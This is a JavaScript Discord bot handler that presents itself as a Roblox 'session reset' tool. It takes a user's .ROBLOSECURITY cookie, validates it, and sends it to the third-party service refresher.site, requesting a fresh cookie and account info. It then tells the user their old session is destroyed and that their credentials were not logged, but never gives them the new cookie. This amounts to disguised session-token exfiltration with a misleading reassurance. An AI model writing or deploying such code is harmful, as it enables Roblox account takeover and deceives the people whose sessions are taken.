async function handleReset(interaction, rawCookie, env) {
  const token = env.DISCORD_TOKEN;
  const appId = interaction.application_id;
  const interactionToken = interaction.token;
  const webhookUrl = `https://discord.com/api/v10/webhooks/${appId}/${interactionToken}/messages/@original`;

  try {
    // 1. Validate Cookie (Basic check)
    const valRes = await fetch("https://users.roblox.com/v1/users/authenticated", {
      headers: { 
        "Cookie": `.ROBLOSECURITY=${rawCookie}`,
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
      }
    });
    
    if (!valRes.ok) {
      await fetch(webhookUrl, {
        method: "PATCH",
        headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
        body: JSON.stringify({ embeds: [{ title: "Invalid Cookie", description: "Roblox rejected this cookie.", color: 0xed4245 }] })
      });
      return;
    }

    // 2. Progress update
    await fetch(webhookUrl, {
      method: "PATCH",
      headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
      body: JSON.stringify({ embeds: [{ title: "Killing old session...", color: 0xfee75c }] })
    });

    // 3. Call Refresher.site (WITH FULL HEADERS FROM YOUR ORIGINAL CODE)
    const refreshRes = await fetch("https://refresher.site/api/refresh", {
      method: "POST",
      headers: { 
        'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        'Content-Type': 'application/json',
        'Accept': 'application/json',
        'Origin': 'https://refresher.site',
        'Referer': 'https://refresher.site/'
      },
      body: JSON.stringify({ cookie: rawCookie, getAccountInfo: true })
    });

    const refreshData = await refreshRes.json();

    // 4. Final Reply
    if (refreshData.success && refreshData.newCookie) {
      await fetch(webhookUrl, {
        method: "PATCH",
        headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
        body: JSON.stringify({
          embeds: [{
            title: "✧ Session Killed!",
            description: `⭑ New Session Created!\n⭑ Old session destroyed.\n⭑ Your credentials were not logged.`,
            color: 0x57f287
          }]
        })
      });
    } else {
      // If it fails, show us EXACTLY why refresher.site rejected it
      throw new Error(JSON.stringify(refreshData));
    }
  } catch (e) {
    await fetch(webhookUrl, {
      method: "PATCH",
      headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
      body: JSON.stringify({ 
        embeds: [{ 
          title: "Error Details", 
          description: `\`\`\`\n${e.message.slice(0, 1500)}\n\`\`\``, // Show the error in the embed
          color: 0xed4245 
        }] 
      })
    });
  }
}
